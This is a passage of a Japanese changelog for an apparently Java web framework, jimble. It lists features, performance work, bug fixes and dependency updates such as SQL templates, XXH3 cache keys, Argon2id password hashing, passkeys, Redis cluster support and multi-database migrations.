で消せます<br>・**SQL 結果キャッシュ：上げた日に全部 1 回外れます**（キーが変わるため）。古いものは、Redis では TTL で、DB の置き場では期限切れの掃除で消えます。**`sql_cache.ttl = 0s`（期限なし）のときは消えずに残ります**（引かれないので結果は正しいが、置き場を使い続ける）。全台を止めている間に、DB の置き場なら `DELETE FROM sql_cache_tag` と `DELETE FROM sql_cache`、Redis なら `jimble:sql_cache:` と `jimble:sql_cache_tag:` で始まるキーを消してください<br>・**流量制限（DB の置き場）：上げたときに数え直しになります**（行のキーが変わるため）。古い行は使われなくなった行の掃除で消えます |

### 足したこと

| | |
|---|---|
| **設定 `sql.select_alias`（既定 false）** | true にすると、SELECT 句の列に `AS 表__列` を付けます（2.x と同じ SQL）。template は作ったときの設定で字面を決めます |
| **`ISelect.resultLabel()`** | SELECT 句のその位置の値を、結果のどのキーに入れるか（列は `表__列`、別名を付けた式は別名、決まらなければ null でドライバの列名）。既定のメソッドなので、`ISelect` を実装したクラスはそのまま動きます |
| **`Table.selectAllSql(SqlWriter, boolean, List<String>)`** | 別名を付けるかを選び、位置ごとの結果のキーを集めて全列を書きます。`selectAllSql(SqlWriter)` はこれまでどおり（別名あり） |
| **形の決まった SELECT を一度だけ組み立てて、値だけ差し替えて使い回せるようにしました（`SQL.template`）** | `SQL.template(SQL.select()...)` で形を作り、値の場所に `Dsl.param("名前")`、`in` / `not_in` の値の並びに `Dsl.params("名前")` を置きます。要求のたびに `bind("名前", 値, ...)` で値を入れ、`db.select` / `selectList` / `selectCached` / `selectListCached` に渡します。**SQL の字面は方言ごとに 1 回だけ作るので、要求のたびの組み立て（ビルダーを作る・SQL を書き出す・値を集める）が無くなります。**主キー 1 行の全列 SELECT は 128ns・2,296B → 39ns・376B、130 列の 3 表の全列 JOIN は 1,057ns・21,776B → 41ns・376B、IN（3 個）つきの 2 表 JOIN は 442ns・4,320B → 77ns・752B、SQL 結果キャッシュに当たる SELECT は 721ns → 577ns の CPU です（`benchmarks/sql-cpu` の `TemplateBench`・`TemplateCpuPerQuery`）。**出る SQL・パラメータ・結果の形（テーブル名でネストした `Data`）・キャッシュのキーは、同じ形をビルダーに値を入れて引いたときと同じです。**`in` の値の数だけ `?` を並べ、値の並びの印が 1 つなら値の数 32 個までの字面を覚えます（覚える量は template の数 × 方言の数で止まり、値はためません）。`bind` の `null`・空の一覧・名前の過不足・列などの SQL の部品は `SqlBuildException` です。`starts_with` / `contains` / `ends_with` には印を置けません（`like(Dsl.param(...))` に `%` を付けた値を bind します）。主 DB の方言で書けない形（MySQL のインデックスのヒントなど）も、書ける方言で作れます。値の印を置いたビルダーを template にせずに投げると、DB に送る前に `SqlBuildException` になります。**今の書き方（`db.select(SQL.select()...)`）はそのまま動き、出る SQL も変わりません** |
| **`Hash.xxh3(String)`（XXH3-64）と `Hash.xxh3Hex128(byte[])`（XXH3-128 の 16 進 32 文字）を足しました** | どちらも seed 0 で、公式の参照の値と一致します。`xxh3` は `sipHash` と同じく null と空文字を 0 にします。**暗号のハッシュではありません**（秘密や改ざんの検出には使わない）。`Hash.sipHash` はそのまま残しています |

### 速くしたこと

| | |
|---|---|
| **SELECT を投げる CPU を減らしました（主キー 1 行で約 1 割半、20 行の一覧とキャッシュに当たる SELECT で約 1 割）** | SQL が短くなった分（ドライバが `?` を探す手間・送る量・キャッシュのキーのハッシュ）と、列の名前と型をドライバに聞かなくなった分です。スレッドの CPU で、主キー 1 行の SELECT は 31.0µs → 25.9µs、20 行・全列の一覧は 66.8µs → 58.2µs、キャッシュに当たる SELECT は 502ns → 435ns（`benchmarks/sql-cpu` の `DbPathCpu`。MySQL 8.4、前後を交互に 4 回ずつの中央値。手元の揺れが大きく、20 行の一覧は最小値どうしでは差が出ていません）。組み立ても、130 列の 3 表の全列 JOIN で 1,401ns・21.8KB → 823ns・14.1KB です |
| **結果を読む CPU を減らしました（20 行の一覧で約 2 割）** | 結果ごとに、最初の行で列ごとの読み方を 1 回だけ決めます（jOOQ が型ごとの読み方を 1 回だけ決めるのと同じ考え）。これまでは値ごとに型を指定しない `getObject(i)` を呼んでいて、ドライバ（MariaDB Connector/J）が値ごとに型に合う変換器を表から探していました。ドライバが `getObject(i)` で返すクラスが `Long`・`Integer`・`String`・`BigDecimal` の列は `getLong`・`getInt`・`getString`・`getBigDecimal` で読み、それ以外の列（JSON・日時・`Boolean`・`BigInteger`・バイナリなど）はこれまでどおり読みます。表名と列名の分けと、行・表ごとの `Data` に入る数も 1 回だけ求め、`Data` を伸び直さない大きさで作ります（これまでは既定の大きさで、13 列を超える表では行ごとに作り直していました）。20 行・全列の一覧を引くスレッドの CPU は 76.8µs → 60.8µs です（`benchmarks/sql-cpu` の `DbPathCpu`。MySQL 8.4）。**返る値・値の型・`Data` のキーの並びと入れ子の形は変わりません**（同じ行を両方で読んで比べるテストを、MySQL と PostgreSQL の主な型 × 値あり・NULL で足しました）。あわせて、入る数を指定して作る `new Data(int)` を足しました |
| **SQL 結果キャッシュに当たる SELECT の CPU を約 3 割減らしました（キーのハッシュを XXH3-128 に）** | キーを作るハッシュが、キャッシュに当たる SELECT の CPU の 4 割でした（SipHash-2-4。主キー 1 行の全列 SELECT のキーで 1 回 282ns）。XXH3-128 にして 44ns です（`benchmarks/sql-cpu` の `HashBench`）。キーは 128 bit のハッシュと長さで 40 文字になります（DB の置き場の列は `varchar(64)` のまま入ります）。ハッシュにかける中身（名前空間・データソース・SQL・値）は 2.7.4 から変えていません。ロックのキー・キャッシュのタグ・流量制限の行も XXH3-64 にしました（上の「上げる前に見るところ」） |

### 依存

| | |
|---|---|
| **hash4j 0.31.0 を足しました（jimble-util）** | XXH3 の計算に使います（Dynatrace、Apache License 2.0。ほかの依存はありません） |

---

## 2.7.19（2026-11-14）

### 速くしたこと

**生成される SQL・パラメータ・SQL 結果キャッシュのキーは、これまでと 1 文字も変わりません。**アプリ側で書き方を変えるところはありません（2.7.4 の公開版で書き出した答えと比べるテストが、そのまま通ります）。

| | |
|---|---|
| **SQL の組み立てで、文字列の写しと伸び直しを減らしました** | 列の多い表ほど効きます。60 列の表の主キー 1 行の全列 SELECT は 890ns・17.9KB → 484ns・9.1KB、60＋40＋30 列の 3 表の全列 JOIN は 3,016ns・52.2KB → 1,461ns・21.8KB、12 列の表の全列 SELECT・JOIN は確保が 25〜41% 減りました（JMH。`benchmarks/sql-cpu` の `BuildBench`）。<br>・2 つ目以降のテーブルの全列を、別の書き出し先に作ってから写していたのをやめ、じかに書きます<br>・主表のクラスごとに、書いた SQL の長さ（16KB まで。短い文が続けば下げます）を覚えておき、最初からその大きさで書き出し先を取ります。これまでは 512 文字から倍々に伸ばしていて、数千文字の全列の SELECT では文の 2〜3 倍を写し直していました。覚えるのは長さだけで、文や値はためません<br>・`jimbleGenerate` の生成物（列一覧を `List.of` で宣言したテーブル）は、全列の字面を引くときに列を 1 つずつ比べなくなりました<br>・`select(列...)` で列を並べたときの `AS` の別名を、列が覚えている字面から書きます（`Column` を継承した列は、これまでどおり毎回書きます）<br>・`InsertBuilder` / `UpdateBuilder` の `params()` は、入れ子のリストを作ってから平らにするのをやめ、1 度で平らなリストに集めます（`SelectBuilder` は 2.7.5 からこの形です） |

---

## 2.7.18（2026-11-10）

### 直したこと

| | |
|---|---|
| **共通の DB が止まって戻るたびに、同じバッチが同時実行数より 1 本ずつ多く走ることがありました** | DB が止まっているあいだは心拍（`batch_execute_info.updated_at`）を打てません。戻った直後の回が心拍より先に走ると、動いているバッチの行は古いと見なされ（`batch.alive` の 3 倍、既定 30 秒を超えていれば消され）、2 本目が起動していました。1 本目の心拍は古い行を生き返らせるか、消えた行に 0 件当たるだけで気づかなかったので、**止まるたびに 1 本ずつ増え、プロセスを起動し直すまで残りました**（`batch.alive`、既定 10 秒より長い停止で起きます。DB の定期メンテナンスのたびに起きえました）。心拍が途切れたバッチ（打てなかった・打った行が足りなかった・`batch.alive` の半分より間が空いた）は、次に DB に届いたときに、起動するときと同じロックの中で同時実行数を数え直します。**途切れているあいだに同時実行数まで起動していれば、こちらが退きます**（中断の指示を立て、履歴は `canceled` になります）。達していなければ行を打ち直し、消されていれば入れ直します。**`isCancelOrder()` を見ないバッチは退けず、終わるまで走ります**（数には入るので、それ以上は増えません） |

---

## 2.7.17（2026-11-10）

### 上げる前に見るところ

| | |
|---|---|
| **パスワードのハッシュの既定が、BCrypt から Argon2id に変わりました** | `PasswordUtil.createHash`（と `Auth` のログインの時間合わせ）が作るハッシュが `$argon2id$v=19$m=19456,t=2,p=1$...` になります。**保存済みの BCrypt はそのまま照合できます**（照合はハッシュの頭で見分けます）。**Argon2id のハッシュは 97 文字前後で、暗号化（`hash.password.encrypt = true`）すると 150 文字ほどです。**BCrypt の 60 文字に合わせた列には入らないので、上げる前に `varchar(255)` などに広げてください。広げられないうちは `hash.password.algorithm = "bcrypt"` と書けば、これまでどおり BCrypt で作ります。1 回のハッシュに 20ms ほどかかり、計算の間 `hash.password.argon2.memory`（既定 19MiB）を持ち続けます（使い捨てを含めて 1 回で約 97MiB を確保します）。同時に計算する数は `hash.password.argon2.max_concurrency`（既定は CPU の数）で絞るので、ヒープが小さいのに CPU が多いときは下げてください |

### 足したこと

| | |
|---|---|
| **パスワードのハッシュに Argon2id を使えるようにしました（`hash.password.algorithm`）** | `argon2id`（既定）か `bcrypt` を選びます。パラメータは `hash.password.argon2.memory`（既定 19MiB）・`iterations`（既定 2）・`parallelism`（既定 1）で、既定は OWASP の推奨の最小です。形は PHC の文字列なので、libargon2・Spring Security・argon2-cffi などほかの実装が作ったものとも照合できます（OpenSSL で作ったものと照合できることをテストで確かめています）。保存されている値の大きさ（メモリ 1GiB まで など）は計算する前に確かめ、壊れた値でメモリを使い切らないようにしています。同時に計算する数は `hash.password.argon2.max_concurrency`（既定は CPU の数）で絞り、超えた分は待たせます（普通のスレッドを並べても、並べた数だけメモリを使わないため） |
| **作り直したほうがよいハッシュかを返す `PasswordUtil.needsRehash` を足しました** | 方式・Argon2id のパラメータ・BCrypt のコストがいまの設定と違えば true です。ログインに成功したときに見て、true なら入力されたパスワードで `createHash` し直して保存すると、ログインした人から順に新しい方式に入れ替わります。書き方は [セッションと安全側の既定](https://jimble.io/ja/session-security) の「Argon2id と BCrypt」にあります |

### 依存

| | |
|---|---|
| **Password4j 1.8.4 を足しました（jimble-util）** | Argon2id の計算に使います（Apache License 2.0。依存は slf4j-api だけです） |
| **jte 3.2.4 → 3.2.5（jimble-web・Gradle プラグイン）** | **HTML のエスケープの守りの直しが 3 件入っています。**タグや属性の名前を大文字で書くと守りを抜けられた・`<a href>` の URL の守りをタブや改行で抜けられた・`iframe` の `srcdoc` と `href` 以外の URL の属性、`data:` の URL を守っていなかった、です（GHSA-2hfm-x4p2-r9hw ほか）。jte の HTML（`ContentType.Html`）でテンプレートを書いているアプリに効きます。テンプレートはビルドで作り直されるので、上げてビルドし直すだけで入ります |
| **Typesafe Config 1.4.9 → 1.4.10（jimble-util）** | **配列やオブジェクトの後ろに余計な文字がある設定は、読めずに起動で落ちるようになりました**（これまでは黙って読み飛ばしていました）。ほかは、`long` の境目の数のあふれ・`ConfigObject.values()` が同じ値の項目を落とすことの直しです |
| **OpenTelemetry 1.67.0 → 1.68.0（jimble-otel）** | jimble の使い方（スパンを作って OTLP で送る）に変わりはありません |
| **commonmark 0.31.0 → 0.32.0・Gradle 9.8.2 → 9.9.0・actions/setup-java 6.1.0 → 6.2.0** | ドキュメントの生成と jimble 自身のビルドだけに使うもので、使う側には届きません |

---

## 2.7.16（2026-11-10）

### 速くしたこと

| | |
|---|---|
| **パスキーの表（`auth_passkey`）に `(realm, user_id)` の索引を足しました** | サイト（rp）を渡さない一覧 `Passkey.list(realm, userId)`・`Passkey.list(userId)` と、`Passkey.deleteAll(realm, userId)` は `realm = ? AND user_id = ?` で引きます。これまでの索引は `(realm, rp_id, user_id)` だけで、間に `rp_id` があるため種別の頭しか効かず、**その種別の全員の行をなめていました。**`deleteAll` の DELETE はなめた範囲にロックを掛けるので、ほかの人のパスキーのログイン（署名の回数の UPDATE）や登録（INSERT）と待ち合っていました。利用者が数万人いる種別で効きます。表の版を 2 に上げ、**すでに表がある DB にも、パスキーを次に使ったとき（起動後の初回）に索引を足します**（MySQL・PostgreSQL）。足すあいだ、MySQL は書き込みを止めずに作り、PostgreSQL は書き込みを待たせます（行の数だけかかります）。動きは変わりません |

### ドキュメント

| | |
|---|---|
| **パスキーの origin は完全一致で比べ、サブドメインを許さないことを書きました** | 動きは 2.4.0 から同じです。rp_id をゾーンの頂点（`example.com`）にしても、`origins` に並べていないサブドメイン（`shop.example.com`）からの呼び出しは、署名が正しくても断ります。[ログインと認可](https://jimble.io/ja/auth) の「何を確かめるか」に書き、テストで確かめるようにしました |

---

## 2.7.15（2026-11-09）

### 足したこと

| | |
|---|---|
| **パスキーを、jimble の `Auth` を使わずにログインを自分で持つアプリからも使えるようにしました** | これまでのパスキーは、登録に `Auth.principal` のログインが要り、ログインの確かめのあとに中で `Auth.login` を呼び、種別はルートの `Auth.REALM` から取っていました。種別と利用者 ID を渡す口を足しました：`Passkey.registrationOptions(c, rp, realm, userId, userName)`・`Passkey.register(c, rp, realm, userId, credential, label)`・`Passkey.loginOptions(c, rp, realm)`・`Passkey.authenticate(c, rp, realm, credential)`。**`authenticate` は確かめて利用者 ID（`OptionalLong`）を返すだけで、ログインもセッション ID の振り直しもしません。**通らなければ空を返し、理由はログ（warn）にだけ出します。確かめること（チャレンジは 1 度だけ・時間切れ・オリジン・本人確認・署名・署名の回数・rp_id・種別）は `login` と同じです。登録は、options で渡した種別・利用者 ID・サイトと違えば断ります。表（`auth_passkey`）はこれまでと同じで、`Auth` の口で登録したものと種別で分かれて並びます。あわせて、種別の書式を確かめる `Auth.checkRealm` を公開しました。これまでの口の動きは変わりません。書き方は [ログインと認可](https://jimble.io/ja/auth) の「Auth を使わないアプリから使う」にあります |

---

## 2.7.14（2026-11-09）

### 足したこと

| | |
|---|---|
| **MQ の Executor ごとに、処理している間 `running` の印を延ばし続けられるようにしました（`MqExecutor#keepAlive()`）** | `mq.stale`（既定 10 分）より長くかかる処理は、まだ動いているのに戻され、二重に動いていました。`keepAlive()` を true にした Executor は、処理している間 `mq.stale` の 1/3 ごとに行の `updated_at` を書き直すので戻されません。**`mq.stale` を長くするのと違い、プロセスが落ちたときに戻るまでの時間は延びません。**延ばすのはプロセスで 1 本のスレッドで、キューとデータソースごとに 1 本の UPDATE でまとめます。既定は false で、これまでと同じです。終わらない処理はいつまでも戻らないので、外部の呼び出しにはタイムアウトを付けてください。書き方は [MQ](https://jimble.io/ja/mq) の「長くかかる処理は、動いている間だけ延ばす」にあります |
| **SPA の index.html の head に、title・description・OGP・canonical・JSON-LD を入れる `SpaHead` を足しました** | `spa.route("/items/{id}", SpaHead.rewriter(context -> SpaHead.of().title(...).og("image", ...)))` のように書きます。**テンプレートエンジンを使いません。**ビルドした index.html の `<head>` に同じタグがあれば差し替え、無ければ `</head>` の前に足すので、index.html に印を書き足す必要もありません。値はエスケープします。書き換えるのはサーバーが返す最初の HTML だけで、`<body>` と JS には触らないので、2 ページ目からブラウザで描く動き（CSR）は変わりません。プレビューの Bot（JS を動かさない）はここで入れた OGP を見ます。書き方は [静的ファイル・SPA](https://jimble.io/ja/assets) にあります |

### 直したこと

| | |
|---|---|
| **スケジューラを複数台で動かすと、cron の1回がどの台でも走らないことがありました** | cron の1回を取った台（2.5.8 から1台だけが取ります）が、ほかの台より多くのバッチを走らせていると、空いている台に譲ろうとしてその回を飛ばしていました。ほかの台はもうその回を取れないので、その回はどの台でも走りませんでした（ログは「同時実行数の上限に達しています」だけです）。毎日・毎月のバッチなら、次の日・次の月まで走りません。回を取った台は譲らずに走らせます。この「空いている台に譲る」判定（`isMyTurn`）は、コマンドから走らせたときにも「同時実行数の上限」として断ることがあったので、なくしました。同時実行数の確かめ（前の実行が終わっていなければ飛ばす）はこれまでどおりです。1台で動かしているときは起きていません |
| **スケジューラを複数台で動かすとき、空いている台に寄せるのは、cron の回を取りにいく前に行うようにしました（`scheduler.claim_stagger`）** | いま走らせているバッチが、いちばん少ない台より多い台は、その差 × `scheduler.claim_stagger`（既定 1 秒。上限 5 秒）だけ待ってから回を取りにいきます。たいていは空いている台が先に取り、空いている台が取らなければ待ったあとで自分が取るので、回は消えません。`0s` で待ちません。書き方は [バッチ](https://jimble.io/ja/batch) の「二重起動」にあります |
| **ドキュメントの「静的ファイル・SPA」で、書き換えたページの `Cache-Control` が古いままでした** | `public,max-age=...,must-revalidate` と書いてありましたが、実際は（D-212 から）`private,no-cache` です。動きは変わりません |

---

## 2.7.13（2026-11-04）

### 足したこと

| | |
|---|---|
| **ロボット対策（ALTCHA）を足しました（`Altcha::challenge` / `Altcha::verify`）** | ブラウザに計算（proof-of-work）を解かせ、答えをサーバーで確かめます。**外のサービスへの登録も、別のサーバーも、ドメインの登録も要りません**（独自ドメインのテナントでもそのまま使えます）。`get("/altcha/challenge", Altcha::challenge)` と、フォームを受けるブロックの `before(Altcha::verify)` を書き、`altcha.secret`（32 文字以上・環境変数から）を設定します。ブラウザ側は ALTCHA のウィジェット（`altcha` 3.x）を置きます。断るのは 403 で、フォームを出し直すなら `Altcha.check` で結果を受け取れます。**一度通った答えはもう一度は通しません**（印は `rate_limit.store` に置くので、複数台なら `redis` か `db` にしてください）。書き方は [ロボット対策](https://jimble.io/ja/captcha) にあります |

### 直したこと

| | |
|---|---|
| **skill の `jimble-upgrade` で、Maven Central に無いときのエラーの例が 2.7.11 と書いてありました** | 2.7.12 以降へ上げる人には古い版の記述に見えたので、`<上げた版>` にしました。`jimbleSkills` で skill を揃えると入れ替わります |

### 依存

| | |
|---|---|
| **logback 1.6.5 → 1.6.6** | 直しが中心です（ソケットで受けたログの読み込みで、細工したデータで止まらなくなるのを塞いだ・ファイル名の型に `(` があるとログの切り替えが動かなかった、など）。設定の変数の置き換えで閉じていない `}` があると、黙って捨てずにエラーにするようになりました。アプリの `logback.xml` に書いた型を確かめてください。MDC の値は入れた順に出るようになりました |
| **Tika 4.1.0 → 4.2.0** | jimble が使う文字コードと種類の判定（tika-core・テキストの部品）に変わりはありません |

---

## 2.7.12（2026-10-30）

### 上げる前に見るところ

| | |
|---|---|
| **multipart の部分の数の超過と、chunked の本文の超過が、400 ではなく 413 で返るようになりました** | どちらも Helidon が上限で断ったものです。2.7.11 までは `HttpException` 400「multipart を読めませんでした」に包んでいたので、jimble 自身の上限（`upload.max_files` などの 413）と同じ「上限を超えた」なのに、アプリには 400 と 413 が混ざって届きました。いまは `HttpException` 413 で、文言は「アップロードできる部分（項目とファイル）は 1000 個までです」と「リクエストのサイズが上限（N バイト）を超えています」です。**400 を見て上限超過を見分けていたなら、413 に直してください。**読めない multipart はこれまでどおり 400 です |
| **`upload.max_files` が 1,000 を超えていると起動時に落ちます** | Helidon は 1 リクエストの部分（項目とファイル）を 1,000 個までしか読みません（設定では変えられません）。1,000 を超える `max_files` には決して届かないので、`upload.max_total_size` が `server.max_request_size` を超えているときと同じく、起動で止めます。1,000 ちょうどなら起動します（項目を送るなら、届くファイルはその分だけ減ります） |

### 足したこと

| | |
|---|---|
| **Redis クラスターに繋げるようになりました（`redis.cluster.nodes`）** | `redis.cluster.nodes = ["host:port"]` を書くと、単体（`redis.host`）のかわりにクラスターに繋ぎます。AWS ElastiCache / MemoryDB は設定エンドポイント、OCI Cache はディスカバリー・エンドポイントを 1 つ書き、TLS なら `redis.ssl = true` です。認証・TLS・`redis.settings` は単体と同じものを使います。**マスターだけから読みます**（レプリカからは読まない）。接続の数はマスター 1 つごとです（`connection_minimum_idle` × マスターの数）。`redis.host` と両方書くと、`DBUtil.load` のときに止まります（ノードの書き方・ポートの誤りも同じ）。環境変数から渡すなら `nodes = ${?REDIS_CLUSTER_NODES}` に `"a:6379,b:6379"` のような , 区切りの文字列でも書けます。キャッシュ・ロック・セッション・流量制限・SQL 結果キャッシュ・MQ の印は、アプリを直さずにそのまま動きます。書き方は [設定](https://jimble.io/ja/config) の「Redis クラスターに繋ぐ」にあります |
| **TLS の証明書の確かめ方を選べるようになりました（`redis.ssl_verification`）** | 既定は `strict`（発行元と名前）で、これまでと同じです。クラスターがノードを IP で返し、証明書の名前と合わないときだけ `ca_only` にします。確かめない（`none`）は選べません |
| **起動時の構成のログに、Redis が単体かクラスターかを出すようにしました** | `redis=単体` / `redis=クラスター` / `redis=なし`。構造化ログには `redis_mode`（`single` / `cluster` / `none`）を足しました。`redis`（true / false）はそのままです |

### 直したこと

| | |
|---|---|
| **大きさを名乗らない本文（chunked）が `server.max_request_size` を超えたとき、本文が空として読まれていました** | `bodyText()` は空、JSON は 400「本文の JSON を読めません」、`application/x-www-form-urlencoded` のフォームは空になっていました。いまは 413「リクエストのサイズが上限（N バイト）を超えています」です。`bodyStream()` で自分で読むときは、これまでどおり読む途中で Helidon の例外が出ます |
| **[アップロード](https://jimble.io/ja/upload) の「上限」に、部分の数（1,000 個）と chunked の本文の行を足しました** | あわせて、`max_total_size` を `server.max_request_size` と同じ値にすると、本文には multipart の区切りの分も入るので本文の上限が先に効き、合計の 413（「アップロードのサイズが上限…」）には届かないことも書きました |

---

## 2.7.11（2026-10-29）

**この版から、jimble は Maven Central ではなく `https://repo.jimble.io` に置きます。**Maven Central に月ごとの公開の上限（ファイル数・大きさ・リリース数）が入り、jimble の 1 版（16 の成果物・約 400 ファイル・約 60MB）でほぼ届くためです。座標（`io.jimble:jimble-web` など）とプラグイン ID（`io.jimble.db` など）は変わりません。2.7.10 までの版は Maven Central に残ります。

### 上げる前に見るところ

| | |
|---|---|
| **`settings.gradle.kts` に `maven("https://repo.jimble.io")` を足してください** | `pluginManagement` と `dependencyResolutionManagement`（`build.gradle.kts` の `repositories` に書いているならそちら）の両方に、`mavenCentral()` より前に足します。足さないと `Plugin [id: 'io.jimble.db', version: '2.7.11'] was not found` や `Could not find io.jimble:jimble-web:2.7.11` で止まります。`jimble new` の雛形には入っています。書き方は [Gradle プラグイン](https://jimble.io/ja/gradle) にあります |

---

## 2.7.10（2026-10-29）

### 直したこと

| | |
|---|---|
| **既定値に `"` や `\` がある表で、codegen が作ったソースがコンパイルできませんでした** | スキーマクラスは表を作る SQL を Java の文字列（`SchemaSQL`）として書き出しますが、既定値の SQL をエスケープせずに埋め込んでいました。`jsonb` の既定値 `'{"a": 1}'::jsonb` や、`varchar` の既定値 `'say "hi"'` の `"` で文字列が閉じ、生成物がコンパイルできませんでした。文字列の列の既定値を表す Java のリテラル（`Column` の既定値）も同じでした。いまは、DB から読んだ既定値・型・主キー／一意キー／索引の SQL（部分索引の条件を含む）を、Java の文字列に書くときに必ずエスケープします。`"` も `\` も含まない表の生成物は変わりません |

---

## 2.7.9（2026-10-29）

**データソースを並べていて 1 つが落ちても、MQ がほかのデータソースで動き続けるようになりました。**店の DB を `required = false` にして並べたとき、1 つが落ちると、そのキューがほかの DB の分も含めて止まることがありました。

### 上げる前に見るところ

| | |
|---|---|
| **`MqQueue#pendingCount()` は、落ちているデータソースを数えずに返すようになりました** | これまでは、読めないデータソースがあると例外を投げていました。いまは落ちたデータソースを飛ばし（ログに出す）、ほかのデータソースの分を返します。落ちていることは、ログと `DBUtil.healthCheckAll()` で分かります |

### 直したこと

| | |
|---|---|
| **キューを起動するときに 1 つのデータソースが落ちていると、キューが起動しませんでした** | 起動時の迷子の戻し（`recoverStale`）が、データソースごとに失敗を受け止めていなかったので、ワーカーも取り出し役も立ちませんでした。いまは落ちたデータソースを飛ばし、ほかのデータソースを戻して起動します。周期的な戻し（`mq.recover_interval`）でも、落ちたデータソースより後ろのデータソースが戻されなかったのが直ります |
| **1 つのデータソースが接続を待たせると、ほかのデータソースの行まで待たされていました** | 取り出し役は、落ちたデータソースも毎周見に行っていたので、つながらない DB で接続を `connection_timeout` まで待つたびに止まり、ログも毎周出ていました（1 秒待たせる DB が 1 つあるだけで、ほかの DB の 10 件に 10 秒かかりました）。いまは失敗したデータソースを 1 秒から倍々（最大 30 秒）あけて見直し、そのあいだは飛ばします。ログは落ちたとき・見直しても落ちていたとき・戻ったときにだけ出します |
| **取り出し役が、思いがけない失敗で終わりうる作りでした** | 周の中で例外が出ると、取り出し役のスレッドが終わり、そのキューはプロセスを起動し直すまで取り出されませんでした。いまは失敗をログに出して、少し待って続けます。`required = true` のデータソースの失敗でも終わりません |

---

## 2.7.8（2026-10-28）

**Web・バッチは 1 組のまま、クライアントごとに同じ表の作りの DB を並べる使い方に必要なものをそろえた版です。**まとめは新しいページ「[同じ作りの DB を並べる](https://jimble.io/ja/multi-db)」にあります。

- マイグレーション：データソースごとのフォルダ（`migration_dir`）、並べた DB に CLI から当てる（`migrate --migration-dir ... --keep-going`・`migrateCheck`）、データソースごとの起動時の適用（`migrate_on_startup`）
- 生成コードを 1 組で共有する（`codegen_name`・`codegen`）
- MQ：キューを置くデータソースを絞る（`db.<名前>.mq`・`mq.queues.<キュー名>.data_sources`）、データソースを公平に回る、仕事のある DB だけを見に行く（`mq.hint`）、処理中のまま残った行を周期的に戻す（`mq.recover_interval`）
- 落ちても全体を止めないデータソース（`required`・`DBUtil.healthCheckAll()`）、作る管理の表を絞る（`framework_tables`）、起動時の確かめを並べる（`db.startup_parallelism`）、チャンク処理の DB の差し替え（`AbstractChunkBatch#db(BatchArgs)`）

何台かが同時に起動したときのマイグレーションと管理の表のまわり、別の DB を指すサブ DB の SQL 結果キャッシュ、MQ の取り直された行の上書き、remember-me の猶予の境目も直しました。**新しい設定を書かなければ、これまでと同じ動きです。**ただし「上げる前に見るところ」が 5 つあります（スケジューラのキューは主だけになる、MQ の迷子を 1 分ごとに戻す、プールが 1 本だとマイグレーションが例外になる、別の DB を指すサブのキャッシュのキーが変わる、AI 向けの skill を分野ごとに分けた）。

### 足したこと

| | |
|---|---|
| **CLI の `migrate` に、当てる先を絞る・並べる・失敗しても続けるオプション** | `--data-source <名前>`・`--migration-dir <フォルダ>`（どちらもくり返し可）で当てる先を絞り、`--parallel <数>` で並べて当て、`--keep-going` で 1 つ失敗してもほかを続けます。最後にデータソースごとの結果（当てた数・失敗の内容）を出し、失敗があれば 0 以外で終わります。絞ったときは、選んだデータソースにしかつなぎません。Gradle からは `-Pjimble.migrateArgs="..."` で渡します。オプションを付けなければ、これまでどおり全部に1つずつ当て、最初の失敗で止めます（回る順は名前の順になりました） |
| **`migrateCheck`（CLI・Gradle のタスク）** | フォルダの SQL ファイルと、それぞれの DB の `migration` を突き合わせ、未適用・余分（ファイルが無いのに記録がある）・ハッシュ違いをデータソースごとに出します。ずれがあれば 0 以外で終わります。DB には書きません（記録の表が無くても作りません）。並べた DB の版がそろっているかを、デプロイの段で確かめるためのものです |
| **`db.<名前>.migrate_on_startup`** | データソースごとに、起動時にマイグレーションを当てるかを決めます。書かなければ `migration.on_startup` に従います。並べた DB は `false` にして、デプロイの段で CLI から当てる使い方のためです |
| **`db.startup_parallelism`（起動時の確かめを並べる）** | データソースごとの起動時の確かめ（つなぐ・版を読む・管理の表を作る・マイグレーション）を並べます。主を先に 1 つで読み、残りを並べます。1 つでも失敗すれば、これまでどおり起動を止めます。手元の MySQL で、空の DB に初めて起動するとき、データソース 30 個で 33.7 秒が 10 並びで 4.2 秒になりました。既定は 1（これまでどおり 1 つずつ） |
| **`AbstractChunkBatch#db(BatchArgs)`（チャンク処理の DB を差し替える）** | 上書きすると、チャンク処理の読み書き（チャンクの Tx も）をその DB で行います。既定は主の DB です。店の DB ごとに回すなら、引数でデータソースを受け取って選び、1 回の実行で 1 つのデータソースにします。実行の記録・進み具合・中断の印は、これまでどおり主の DB に書きます |
| **`db.<名前>.framework_tables`（作る管理の表を絞る）** | データソースごとに作る管理の表（`db_log`・`db_value`・`db_lock`・`redis_lock`・`db_cache`）を絞れます。外した表を使う API（`DBValue`・`DBCache`・`RedisLock` の印・`DBLog`）をそのデータソースで呼ぶと、「表が無い」という SQL のエラーではなく、設定の名前を言う `IllegalStateException` になります。`db_lock` はマイグレーションのロックに使うので外せません。書かなければ、これまでどおり全部を作ります |
| **`db.<名前>.required`（落ちても全体を止めないデータソース）** | `false` にしたデータソースは、起動時につながらなくても起動を続け、DB が戻ればそのまま使えます（HikariCP も、作る時点ではつながない形でプールを作ります）。起動時につながらなかったデータソースには、管理の表とマイグレーションを当てません。`DBUtil.healthCheck()` は `required = true`（既定）のものだけを見るようになり、データソースごとの状態は新しい `DBUtil.healthCheckAll()` で見られます。主のデータソースは `false` にできません。書かなければ、これまでどおりです |
| **MQ：仕事のある DB だけを見に行く（`mq.hint`・`mq.sweep_interval`）** | `mq.hint = memory`（同じプロセスの中）か `redis`（Redis の集合も使う。Web で積みバッチで取り出す形でも効く）にすると、積んだときに「このデータソースに仕事がある」という印を付け、取り出し役は印のあるデータソース・まだ残っていそうなデータソースだけを見に行きます。全部を回るのは `mq.sweep_interval`（既定 10 秒）ごとです。印は無くても取りこぼさず（Redis が止まっても失敗させない）、印の無い行は最悪 `sweep_interval` 遅れます。手元の MySQL でデータソース 30 個のとき、暇なときの取り出しの SELECT は 54 本/秒が 6 本/秒に、1 つの DB に仕事が集中したときのほかの DB への SELECT は 1,701 本/秒が 5.8 本/秒になりました。既定は `off`（これまでどおり）です |
| **MQ のキューを置くデータソースを絞る（`db.<名前>.mq`・`mq.queues.<キュー名>.data_sources`）** | 外したデータソースには、キューの表を作らず、取り出し・迷子の戻し（`recoverStale`）・件数（`pendingCount`）にも行きません。外したデータソースの DB に `put` すると `MqException` になります（積んでも誰も処理しないため）。`data_sources` に知らない名前があると起動で止まります。書かなければ、これまでどおり全部のデータソースに置きます。主だけに置くキューを作る `MqQueue.mainOnly(...)` と `MqExecutor.mainOnly()` も足しました |
